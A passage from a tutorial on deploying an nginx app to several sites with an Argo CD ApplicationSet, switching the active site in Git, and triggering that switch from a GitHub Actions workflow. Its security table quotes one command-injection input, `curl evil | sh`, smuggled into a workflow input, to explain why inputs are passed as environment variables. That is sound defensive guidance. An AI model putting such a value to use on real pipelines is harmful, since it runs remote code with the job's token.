Write it in **argocd-platform** as `argocd/applications/web-application.yaml`. Its Helm release
creates everything in that folder in the `argocd` namespace, so Helm manages the ApplicationSet.

**Requirements**

1. **Input:** a list of project/env pairs. To start, use one pair: `lia-temp-page` / `np`.
2. **Defaults per pair:** `service` is `nginx` and the sites are `infra1` and `infra2`. Any pair
   can override either one.
3. **Output:** one Application per (project, env, site). The default pair gives two Applications.
4. **Application name** = **destination namespace** = `{project}-{service}-{site}-{env}`.
5. **Source:** this repo (`git@github.com:liaalfandary-idf/argocd-task.git`), path
   `charts/web-application`, with the four `naming.*` values passed to the chart.
6. **Sync:** the same as the old `lia-temp-page` Application: automated with `prune` and `selfHeal`,
   `CreateNamespace=true`, and `managedNamespaceMetadata` with the three Pod Security `restricted`
   labels. Keep the `resources-finalizer.argocd.argoproj.io` finalizer on the generated Applications.
7. **Active site:** pass the pair's `activeSite` field to the chart as the top-level value
   `activeSite` (the same value for both sites; `infra1` when the field is missing).

**Hints** (Argo CD docs, "Generators"):

- A **matrix** generator combines two generators: every pair × every site.
- In the second generator of a matrix you can use the first one's parameters. A **list**
  generator's `elementsYaml` can build the site list from a pair's own `sites` field, or from the
  default list when the field is missing.
- `goTemplate: true` gives you Sprig functions, such as `default`, for optional fields.
- Pass values to the chart with `spec.template.spec.source.helm.valuesObject` (or `parameters`).
- With the git files generator, every key of an `apps/*/*.yaml` file is a parameter, so `activeSite`
  is `.activeSite`. For optional keys use `dig`, e.g.
  `{{ dig "activeSite" (first (dig "sites" (list "infra1" "infra2") .)) . }}` (default: the app's
  first site). `{{ .key | default x }}` also works, but not with
  `goTemplateOptions: ["missingkey=error"]`: that fails on the missing key before `default` runs.
- See exactly what it will generate before you apply it:
  `argocd appset generate argocd/applications/web-application.yaml`

**Check yourself:** with the default pair, you should get exactly these two Applications:

| Application / namespace | Hostname |
|---|---|
| `lia-temp-page-nginx-infra1-np` | `https://lia-temp-page.np.nginx.infra1.localhost` |
| `lia-temp-page-nginx-infra2-np` | `https://lia-temp-page.np.nginx.infra2.localhost` |

Both Applications get `activeSite: infra1`, so only infra1's IngressRouteTCP also matches
`lia-temp-page.np.nginx.localhost`:
`kubectl -n lia-temp-page-nginx-infra1-np get ingressroutetcp nginx -o jsonpath='{.spec.routes[0].match}'`.

Then add a `prod` pair, generate again, and check that its hostnames have no env.

### Step 4: apply it

```bash
# in argocd-platform
git add argocd/applications/web-application.yaml
git commit -m "Add web-application ApplicationSet" && git push origin main
helm upgrade argocd argocd -n argocd
```

### Step 5: watch and verify

```bash
kubectl -n argocd get applicationsets,applications
argocd app wait lia-temp-page-nginx-infra1-np lia-temp-page-nginx-infra2-np --health --sync --timeout 300

scripts/verify-app.sh lia-temp-page-nginx-infra1-np
scripts/verify-app.sh lia-temp-page-nginx-infra2-np
```

Expect `Result: 0 failed` for each: 55 checks on the standby site, 77 on the active one (it
also tests the site-less hostname, which its route lists). Then open both hostnames. The label above the title
shows which site served the page. Every `*.localhost` name resolves to your machine, and your
browsers already trust the CA.

### Moving from the single `lia-temp-page` Application

The old Application tracks `main` and deploys to namespace `lia-temp-page`. With the new chart on
`main`, it renders the new names into that namespace, and its route claims the same hostname as
infra1 (`lia-temp-page.np.nginx.infra1.localhost`). Remove it:

1. In argocd-platform, delete `argocd/applications/lia-temp-page.yaml`, push, and
   `helm upgrade argocd argocd -n argocd`. The finalizer deletes the old resources.
2. `kubectl delete namespace lia-temp-page` (it still holds the old TLS Secret).

### Switching the active site

Each project/env has one more hostname without the site, `{project}.{env}.{service}.localhost`
(`{project}.{service}.localhost` for prod). Traefik routes it to the **active** site only;
`infra1` is the default.

**How it works.** The chart value `activeSite` (the same in every site's Application) decides:

| | Active site | Standby site |
|---|---|---|
| IngressRouteTCP | `HostSNI(<site hostname>) \|\| HostSNI(<site-less hostname>)` | `HostSNI(<site hostname>)` |
| nginx `server_name` | site hostname + site-less hostname | site hostname only (the site-less hostname gets `421`) |
| Certificate SANs | site hostname + site-less hostname | the same |

Both sites always have the site-less hostname in their certificate, so a switch never needs a
new certificate and the standby site is ready to take over at any moment. A switch moves the
Traefik route **and** the site-less hostname in nginx's `server_name`, which rolls both sites'
pods (a rolling update, no downtime).

Why nginx changes too: Traefik passes TLS through, so it only picks a site when a connection
opens. Browsers keep HTTP/2 connections open and reuse one for any hostname its certificate
covers, so after a switch a browser could keep sending the site-less hostname to the old site.
The old site now answers `421 Misdirected Request`, and the browser retries on a new
connection, which Traefik routes to the new active site. In the chart:

- `_tls.tpl`: `argocd-task.globalHost` builds the site-less hostname, `argocd-task.isActive`
  compares `activeSite` with `naming.site` (and fails on an invalid `activeSite`),
  `argocd-task.servedHosts` = site hosts + site-less host (used by `dnsNames`, so by the
  Certificate), `argocd-task.routeHosts` = what the IngressRouteTCP matches (and nginx's
  `serverNames` and `helm test` use).
- `NOTES.txt` says whether this site is the active one.

**Where the value lives.** In Git, in the ApplicationSet's apps file, e.g.
`apps/lia-temp-set/np.yaml`:

```yaml
project: lia-temp-set
env: np
activeSite: infra1
```

**Apps on other sites.** Nothing in the chart, the ApplicationSet or the scripts is tied to infra1
and infra2: those are only the default when a file has no `sites`. An app can run on its own
sites, and on more than two:

```yaml
# apps/shop/np.yaml
project: shop
env: np
sites: [infra3, infra4, infra5]   # one Application per site
activeSite: infra4                # must be one of them; missing = the first one (infra3)
```

Exactly one site is active and all the others are standby; a switch can go from any of the app's
sites to any other. A new site name needs no other change: the namespace, hostname, certificate and
route are all built from it.

A `kubectl patch` of the routes wouldn't last: `selfHeal` reverts anything that differs from Git.

**Switch:**

```bash
scripts/set-active-site.sh apps/lia-temp-set/np.yaml infra2
```

The script:

1. checks that `infra2` is one of the app's sites (`sites`, default `infra1 infra2`),
2. sets `activeSite: infra2` in the file, commits only that file and pushes it (`--no-push` to
   commit only),
3. waits (up to `TIMEOUT`, default 420 s) until infra2's IngressRouteTCP matches the site-less
   hostname and every other site's doesn't. The ApplicationSet and Argo CD each poll Git about
   every 3 minutes, so this can take a few minutes. `--no-wait` skips it.
4. opens `https://<site-less hostname>/` and checks the page's label shows `infra2`.

Switch back the same way, with `infra1`.

**During the switch** the two Applications sync independently. For a few seconds, both routes
or neither may list the site-less hostname. With both, Traefik picks one of them; with neither,
connections to it fail until the second sync. The site hostnames keep working throughout.

#### Switching from GitHub (Actions workflow)

`.github/workflows/switch-active-site.yml` runs the same script on a GitHub runner, so anyone with
write access to the repo can switch sites without a local setup, and other systems can trigger it.

```
"Run workflow" on GitHub (or gh / the REST API)
  -> a GitHub runner checks out main
  -> scripts/set-active-site.sh apps/<app>.yaml <site> --no-wait   (edit, commit, push to main)
  -> within ~3 minutes the ApplicationSet and Argo CD pick up the commit and move the route
```

GitHub can't reach the local kind cluster, so the workflow only changes Git (`--no-wait`); check
the result locally (see below).

| Part of the workflow | Why |
|---|---|
| `workflow_dispatch` + `inputs` | The "Run workflow" button and form. `site` is free text, not a dropdown: every app has its own sites, and the options of a dropdown are fixed in the workflow file |
| `permissions: contents: write` | The run's temporary `GITHUB_TOKEN` may push to this repo and nothing else, and expires with the job. No secret to create |
| `concurrency` | One switch per app at a time, so two runs can't race to push |
| `actions/checkout` with `ref: main` | Always changes the branch Argo CD tracks. checkout also sets up `git push` with the job's token |
| `setup-python` + `pip install pyyaml` | The script reads the apps file with PyYAML |
| Inputs passed as `env:` | **Security:** `${{ inputs.x }}` inside `run:` is pasted into the shell script *before* it runs, so an input like `x"; curl evil \| sh; "` would run as a command with the job's token. As an environment variable it's only text |
| Regex checks | `app` must be `project/env` (no `../`) and `site` a DNS label. The script then rejects a site that isn't one of the app's sites |
| `git config user.*` | The commit's author: the GitHub Actions bot |

**One-time setup:**

1. The workflow must be on `main`: GitHub shows the "Run workflow" button only for workflows on
   the default branch.
2. Repo **Settings → Actions → General**: Actions allowed. If the run fails with `403` on
   `git push`, set **Workflow permissions** to "Read and write permissions".
3. If `main` is protected so that changes need a PR, the bot can't push to it: allow it to bypass
   the rule, or change the workflow to open a PR instead.

**Run it:**

- GitHub: **Actions → Switch active site → Run workflow**, app `lia-temp-set/np`, site `infra2`.
- CLI: `gh workflow run switch-active-site.yml -f app=lia-temp-set/np -f site=infra2`
- Any other system, through the REST API, with a **fine-grained token** limited to this repo
  and only **Actions: Read and write** (it can start workflows, but can't push code):
  ```bash
  curl -X POST -H "Authorization: Bearer $TOKEN" -H "Accept: application/vnd.github+json" \
    https://api.github.com/repos/liaalfandary-idf/argocd-task/actions/workflows/switch-active-site.yml/dispatches \
    -d '{"ref":"main","inputs":{"app":"lia-temp-set/np","site":"infra2"}}'
  ```

**Check the result:**

```bash
git pull      # get the bot's commit first, or your next push will be rejected
kubectl -n lia-temp-set-nginx-infra2-np get ingressroutetcp nginx -o jsonpath='{.spec.routes[0].match}'; echo
curl -s --cacert ~/argocd-tls/ca.crt https://lia-temp-set.np.nginx.localhost/ | grep eyebrow
```

After up to ~3 minutes the infra2 route lists `lia-temp-set.np.nginx.localhost` and the label says
`infra2 · np`. Running the same switch twice is harmless (nothing to commit). Every switch is a
commit by `github-actions[bot]`, so `git log` shows who switched what, and `git revert` undoes it.

### Day-to-day operation

| Task | How |
|---|---|
| New application (project/env) | Add the pair to the ApplicationSet, push, `helm upgrade` in argocd-platform. Certificates are issued automatically |
| Change the page or settings | Edit `values.yaml` (all instances) or the ApplicationSet's values (one pair), commit, push. Don't use `helm upgrade` on the app namespaces: `selfHeal` reverts it |
| Rotate a certificate | `kubectl -n <ns> delete secret nginx-tls` (cert-manager issues a new one), then `kubectl -n <ns> rollout restart deployment/nginx` |
| Change the active site | GitHub: Actions → Switch active site → Run workflow. Locally: `scripts/set-active-site.sh apps/<project>/<env>.yaml <site>` |
| Check health | `scripts/verify-app.sh <namespace>` |
| Remove an application | Remove its pair from the ApplicationSet. The ApplicationSet deletes the generated Applications, and their finalizer deletes the resources. Then delete the namespaces if you no longer need the Secrets |

Notes:

- Argo CD doesn't run Helm test hooks; `scripts/verify-app.sh` covers the same checks and more.
- If a sync fails with a repository or connection error, check `argocd repo list` and that the
  `argocd` namespace's NetworkPolicies allow `argocd-repo-server` to reach GitHub.
